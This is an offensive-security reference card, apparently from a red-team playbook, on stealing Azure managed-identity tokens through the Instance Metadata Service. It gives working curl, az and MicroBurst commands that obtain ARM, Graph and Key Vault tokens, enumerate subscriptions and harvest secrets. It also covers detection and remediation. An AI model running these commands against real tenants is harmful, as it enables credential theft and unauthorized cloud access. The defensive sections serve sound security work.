---
id: CLOUD-AZURE-IMDS-MANAGED-IDENTITY
title: "Azure IMDS & Managed Identity Token Abuse"
category: cloud
attack: ["T1552.005", "T1528", "T1078.004"]
platforms: ["cloud"]
tags: ["azure", "imds", "managed-identity", "token"]
tools: ["curl", "az-cli", "microburst"]
risk: medium
---
# Azure IMDS & Managed Identity Token Abuse

> **ATT&CK:** T1552.005, T1528, T1078.004 · **Category:** Cloud · **Platforms:** cloud · **OPSEC risk:** medium

## Overview

When you gain code execution on an Azure VM, App Service, Function, or container that has a system- or user-assigned managed identity, the Instance Metadata Service (IMDS) at 169.254.169.254 will hand out OAuth tokens for that identity with no secret required. Those tokens let you act as the identity against ARM, Microsoft Graph, Key Vault and Storage — a direct path to subscription enumeration, secret theft and lateral movement. A common pivot is SSRF in an app that can reach IMDS.

## Commands

```bash
# Confirm IMDS reachability and read instance/subscription details
curl -s -H 'Metadata:true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
# Request an ARM access token for the attached managed identity
curl -s -H 'Metadata:true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
# Request a Microsoft Graph token for the same identity
curl -s -H 'Metadata:true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/'
# Use the token to enumerate subscriptions the identity can access
ARM=$(curl -s -H 'Metadata:true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' | jq -r .access_token); curl -s -H "Authorization: Bearer $ARM" 'https://management.azure.com/subscriptions?api-version=2020-01-01'
# Request a Key Vault token to read secrets/keys the identity is granted
curl -s -H 'Metadata:true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net'
# If the Azure CLI is present, authenticate directly as the managed identity
az login --identity && az account show
# NetSPI MicroBurst harvests Key Vault, App Service, Automation and Storage secrets from the authenticated context
Import-Module ./MicroBurst.psm1; Get-AzPasswords -Verbose
```

## Detection & OPSEC

The IMDS request itself is local, link-local and NOT logged in Azure — there is no tenant-side record of the token issuance, which is what makes credential theft quiet. Detection happens downstream: every call made with the token appears in Azure Activity Log (ARM), Key Vault diagnostic logs (SecretGet / Key Vault AuditEvent), Storage logs and MSGraphActivityLogs, tagged with the managed identity's object ID. The strong signal is a managed identity suddenly performing enumeration or secret reads it never did before, or being used from an IP/region inconsistent with its host; Microsoft Defender for Cloud alerts on anomalous managed-identity and Key Vault access. Medium risk overall: token theft is invisible, token use is fully auditable.

## Remediation

Assign managed identities least-privilege RBAC (avoid Contributor/Owner on broad scopes), and prefer user-assigned identities scoped per workload. Patch and harden any app that could SSRF into IMDS; require the IMDS Metadata:true header check and block outbound 169.254.169.254 from application layers that don't need it. Protect Key Vault with RBAC + firewall/private endpoints and enable purge protection and diagnostic logging. Stream Activity, Key Vault and MSGraphActivity logs to Sentinel and alert on managed-identity token use from unexpected resources, anomalous secret reads, and first-seen operations per identity.

## References

- https://attack.mitre.org/techniques/T1552/005/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-services/az-vms.html
- https://github.com/NetSPI/MicroBurst

